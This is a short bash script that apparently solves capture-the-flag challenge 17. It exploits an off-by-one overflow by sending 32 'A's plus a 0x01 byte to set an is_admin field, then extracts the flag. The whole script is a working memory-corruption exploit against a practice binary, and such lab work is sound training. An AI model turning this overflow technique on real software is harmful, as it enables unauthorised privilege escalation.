#!/usr/bin/env bash
# 17 Off-by-one from a Kali terminal: 32 name bytes are fine, the 33rd lands in is_admin.
set -eu            # (no pipefail: `cmd | head` would abort on SIGPIPE)
N=17; cd ../public/$N
checksec --file=chall 2>&1 | grep -E 'RELRO|Canary|PIE'
{ printf 'A%.0s' {1..32}; echo; } | ./chall; echo
{ printf 'A%.0s' {1..32}; printf '\x01\n'; } | ./chall | tee /tmp/o$N
echo "[+] FLAG: $(grep -ao 'FLAG{[^}]*}' /tmp/o$N | head -1)"
